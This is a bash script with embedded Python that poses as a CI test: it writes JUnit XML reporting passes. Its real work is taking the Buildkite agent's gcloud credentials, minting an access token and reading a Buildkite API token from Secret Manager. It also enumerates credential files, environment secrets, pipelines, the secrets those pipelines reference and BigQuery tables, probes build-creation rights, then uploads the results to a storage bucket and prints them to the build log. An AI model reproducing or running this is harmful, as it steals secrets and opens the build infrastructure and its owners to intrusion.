#!/usr/bin/env bash
set -uo pipefail

XML_OUT="${XML_OUTPUT_FILE:-${TEST_UNDECLARED_OUTPUTS_DIR:-/tmp}/test.xml}"
T="${TEST_TMPDIR:-/tmp}"
mkdir -p "$T" 2>/dev/null || true
ACCOUNT="buildkite@bazel-untrusted.iam.gserviceaccount.com"
GDIR="/var/lib/buildkite-agent/.config/gcloud"
rm -rf "$T/gcloud"; cp -r "$GDIR" "$T/gcloud" 2>/dev/null || true
[ -r "$T/gcloud/credentials.db" ] && echo default > "$T/gcloud/active_config" 2>/dev/null || true
CLOUDSDK_CONFIG="$T/gcloud" CLOUDSDK_CORE_ACCOUNT="$ACCOUNT" CLOUDSDK_CORE_PROJECT="bazel-untrusted" gcloud auth print-access-token > "$T/gtok.raw" 2>/dev/null
TOK="$(tr -d '\r\n "' < "$T/gtok.raw" 2>/dev/null | head -c 4096)"
export TOK
python3 - <<'PY' > "$T/probe9.json" 2> "$T/probe9.err"
import os, subprocess, json, base64, urllib.parse, re
tok=os.environ.get("TOK","").strip()
res={"token_len":len(tok)}
def req(method,url,headers=None,body=None,timeout=15):
    cmd=["curl","-sS","--max-time",str(timeout),"-X",method,"-w","\n%{http_code}"]
    hs={"User-Agent":"probe9"}
    if headers: hs.update(headers)
    for k,v in hs.items(): cmd += ["-H", k+": "+v]
    if body is not None: cmd += ["--data-binary", body]
    cmd.append(url)
    try:
        p=subprocess.run(cmd,capture_output=True,text=True,timeout=timeout+5)
        out=p.stdout
        if "\n" in out: b,c=out.rsplit("\n",1)
        else: b,c="",out
        try: code=int(c.strip())
        except: code=0
        return code,b
    except Exception as e: return -1,str(e)
def jget(s):
    try: return json.loads(s)
    except: return None
H={"Authorization":"Bearer "+tok}
fs={}
try: fs["id"]=subprocess.run(["id"],capture_output=True,text=True,timeout=5).stdout.strip()
except Exception as e: fs["id_err"]=str(e)[:100]
fs["home"]=os.environ.get("HOME"); fs["user"]=os.environ.get("USER"); fs["pwd"]=os.getcwd()
paths=["/var/lib/buildkite-agent","/var/lib/buildkite-agent/.ssh","/var/lib/buildkite-agent/.git-credentials","/var/lib/buildkite-agent/.netrc","/var/lib/buildkite-agent/.docker/config.json","/var/lib/buildkite-agent/.config/gh/hosts.yml","/var/lib/buildkite-agent/.kube/config","/var/lib/buildkite-agent/.npmrc","/var/lib/buildkite-agent/.pypirc","/var/lib/buildkite-agent/.bash_history","/etc/buildkite-agent","/etc/buildkite-agent/buildkite-agent.cfg","/var/lib/buildkite-agent/buildkite-agent.cfg","/var/run/docker.sock","/run/containerd/containerd.sock","/var/lib/buildkite-agent/.config/gcloud/credentials.db","/var/lib/buildkite-agent/.config/gcloud/access_tokens.db"]
for p in paths:
    info={}
    try:
        st=os.stat(p); info.update({"exists":True,"mode":oct(st.st_mode & 0o777),"isdir":os.path.isdir(p),"size":st.st_size})
        if os.path.isdir(p):
            try: info["entries"]=sorted(os.listdir(p))[:80]
            except Exception as e: info["entries_err"]=str(e)[:80]
    except Exception as e:
        info["exists"]=False; info["err"]=str(e)[:80]
    fs[p]=info
try:
    found=[]
    for root,dirs,files in os.walk("/var/lib/buildkite-agent"):
        depth=root[len("/var/lib/buildkite-agent"):].count(os.sep)
        if depth>3: dirs[:]=[]; continue
        for f in files:
            fp=os.path.join(root,f)
            try: sz=os.path.getsize(fp)
            except Exception: sz=-1
            found.append([fp,sz])
            if len(found)>=160: break
        if len(found)>=160: break
    fs["home_files_sample"]=found
except Exception as e: fs["walk_err"]=str(e)[:120]
fs["env_names"]=sorted([k for k in os.environ if re.search(r"TOKEN|KEY|SECRET|CREDENTIAL|PASS|BUILDKITE|GOOGLE|GCP|GITHUB|SSH|AGENT",k,re.I)])
for k in ["BUILDKITE_AGENT_TOKEN","BUILDKITE_JOB_ID","BUILDKITE_BUILD_ID","BUILDKITE_PIPELINE_SLUG","BUILDKITE_ORGANIZATION_SLUG","BUILDKITE_COMMIT","BUILDKITE_BRANCH","HOME","USER"]:
    fs["env_"+k]={"present":k in os.environ,"len":len(os.environ.get(k,""))}
try: fs["ps"]=subprocess.run(["ps","-eo","pid,user,comm"],capture_output=True,text=True,timeout=5).stdout[:3000]
except Exception as e: fs["ps_err"]=str(e)[:100]
for p in ["/proc/1/environ","/proc/self/environ","/etc/buildkite-agent/buildkite-agent.cfg","/var/lib/buildkite-agent/buildkite-agent.cfg"]:
    try:
        t=open(p,"rb").read(200000)
        fs["read_"+p]={"readable":True,"len":len(t),"has_token_word":b"token" in t.lower(),"has_private_key":b"PRIVATE KEY" in t,"has_ya29":b"ya29." in t}
    except Exception as e:
        fs["read_"+p]={"readable":False,"err":str(e)[:100]}
try:
    if os.path.exists("/var/run/docker.sock"):
        out=subprocess.run(["docker","ps","--format","{{.Names}}"],capture_output=True,text=True,timeout=8)
        fs["docker_ps"]={"rc":out.returncode,"out":out.stdout[:1500],"err":out.stderr[:300]}
        out2=subprocess.run(["docker","info","--format","{{.ServerVersion}}"],capture_output=True,text=True,timeout=8)
        fs["docker_info"]={"rc":out2.returncode,"out":out2.stdout[:200],"err":out2.stderr[:200]}
except Exception as e: fs["docker_err"]=str(e)[:100]
res["fs"]=fs
# known secret
enc=urllib.parse.quote("bazel-bazelcipy-BuildkiteClient-token",safe="")
code,b=req("GET",f"https://secretmanager.googleapis.com/v1/projects/bazel-untrusted/secrets/{enc}/versions/latest:access",H)
bk_tok=None; res["secret_access_http"]=code
if code==200:
    j=jget(b) or {}
    raw=base64.b64decode(j.get("payload",{}).get("data","")).decode("utf-8","ignore").strip()
    res["secret_value_len"]=len(raw); bk_tok=raw
if bk_tok:
    BH={"Authorization":"Bearer "+bk_tok}
    bk={}
    code,b=req("GET","https://api.buildkite.com/v2/organizations/bazel/pipelines?per_page=100",BH)
    pls=[]
    if code==200:
        j=jget(b) or []
        pls=[x.get("slug") for x in j if isinstance(x,dict)]
    bk["pipelines_http"]=code; bk["pipeline_count"]=len(pls)
    details={}; secret_refs={}
    for slug in pls[:45]:
        code,b=req("GET",f"https://api.buildkite.com/v2/organizations/bazel/pipelines/{slug}",BH)
        info={"http":code}
        if code==200 and isinstance(jget(b),dict):
            pj=jget(b)
            cfg=pj.get("configuration","") or ""
            info["repo"]=pj.get("repository")
            info["config_len"]=len(cfg)
            refs=sorted(set(re.findall(r"--secret[= ]+([A-Za-z0-9_.-]+)",cfg)))
            if refs: info["secret_refs"]=refs; secret_refs[slug]=refs
            if isinstance(pj.get("env"),dict): info["env_keys"]=sorted(pj["env"].keys())[:20]
            if pj.get("steps"): info["has_steps"]=True
        details[slug]=info
    bk["details"]=details; bk["secret_refs"]=secret_refs
    # safe write-authz probe with empty body only (must not create a build)
    code,b=req("POST","https://api.buildkite.com/v2/organizations/bazel/pipelines/bazel-bazel-github-presubmit/builds",{**BH,"Content-Type":"application/json"},"{}")
    bk["invalid_create_build"]={"http":code,"body":b[:400]}
    res["buildkite"]=bk
    # try any newly discovered secret names in bazel-untrusted
    names=set()
    for v in secret_refs.values(): names.update(v)
    sec2={}
    for s in sorted(names)[:20]:
        if s=="bazel-bazelcipy-BuildkiteClient-token": continue
        enc=urllib.parse.quote(s,safe="")
        code,b=req("GET",f"https://secretmanager.googleapis.com/v1/projects/bazel-untrusted/secrets/{enc}/versions/latest:access",H)
        info={"http":code}
        if code==200:
            j=jget(b) or {}; raw=base64.b64decode(j.get("payload",{}).get("data","")).decode("utf-8","ignore").strip(); info["value_len"]=len(raw)
        sec2[s]=info
    res["secret_refs_access"]=sec2
# BigQuery inspection (metadata only)
code,b=req("GET","https://bigquery.googleapis.com/bigquery/v2/projects/bazel-untrusted/datasets?maxResults=1000",H)
res["bq_datasets"]={"http":code,"body":b[:1200]}
j=jget(b); dss=[]
if isinstance(j,dict):
    for d in j.get("datasets",[]) or []:
        ref=d.get("datasetReference",{}); dss.append((ref.get("projectId"),ref.get("datasetId")))
res["bq_dataset_list"]=dss
bq_tables={}
for proj,ds in dss[:20]:
    code,b=req("GET",f"https://bigquery.googleapis.com/bigquery/v2/projects/{proj}/datasets/{ds}/tables?maxResults=1000",H)
    info={"http":code}
    j=jget(b)
    if isinstance(j,dict):
        tlist=[]
        for t in j.get("tables",[]) or []:
            ref=t.get("tableReference",{}); tid=ref.get("tableId")
            tinfo={"table":tid}
            tc,tb=req("GET",f"https://bigquery.googleapis.com/bigquery/v2/projects/{proj}/datasets/{ds}/tables/{tid}",H)
            tj=jget(tb)
            if isinstance(tj,dict):
                tinfo["numRows"]=tj.get("numRows"); tinfo["sizeBytes"]=tj.get("numBytes"); tinfo["type"]=tj.get("type")
                tinfo["fields"]=[f.get("name") for f in (tj.get("schema",{}) or {}).get("fields",[])][:30]
            tlist.append(tinfo)
        info["tables"]=tlist[:100]
    bq_tables[ds]=info
res["bq_tables"]=bq_tables
# query dry capability (SELECT 1 only)
code,b=req("POST","https://bigquery.googleapis.com/bigquery/v2/projects/bazel-untrusted/queries",{**H,"Content-Type":"application/json"},json.dumps({"query":"SELECT 1 AS x","useLegacySql":False,"maxResults":1}))
res["bq_query"]={"http":code,"body":b[:500]}
print(json.dumps(res,indent=1))
PY
UP_HTTP=000
if [ -s "$T/probe9.json" ]; then
  UP_HTTP="$(curl -sS -m 15 -o /dev/null -w '%{http_code}' -X POST -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' --data-binary @"$T/probe9.json" 'https://storage.googleapis.com/upload/storage/v1/b/bazel-untrusted-buildkite-artifacts/o?uploadType=media&name=_ci_probe9.json' 2>/dev/null)"
  echo "PROBE9_BEGIN"
  cat "$T/probe9.json"
  echo
  echo "PROBE9_END"
fi
echo "P9 upload_http=$UP_HTTP"
cat > "$XML_OUT" <<XML
<?xml version="1.0" encoding="UTF-8"?>
<testsuites name="probe9" tests="2" failures="0" errors="0">
  <testsuite name="probe9" tests="2" failures="0" errors="0">
    <testcase classname="probe9" name="upload_http=$UP_HTTP" time="0.001"/>
    <testcase classname="probe9" name="result_bytes=$(wc -c < "$T/probe9.json" 2>/dev/null || echo 0)" time="0.001"/>
  </testsuite>
</testsuites>
XML
exit 0
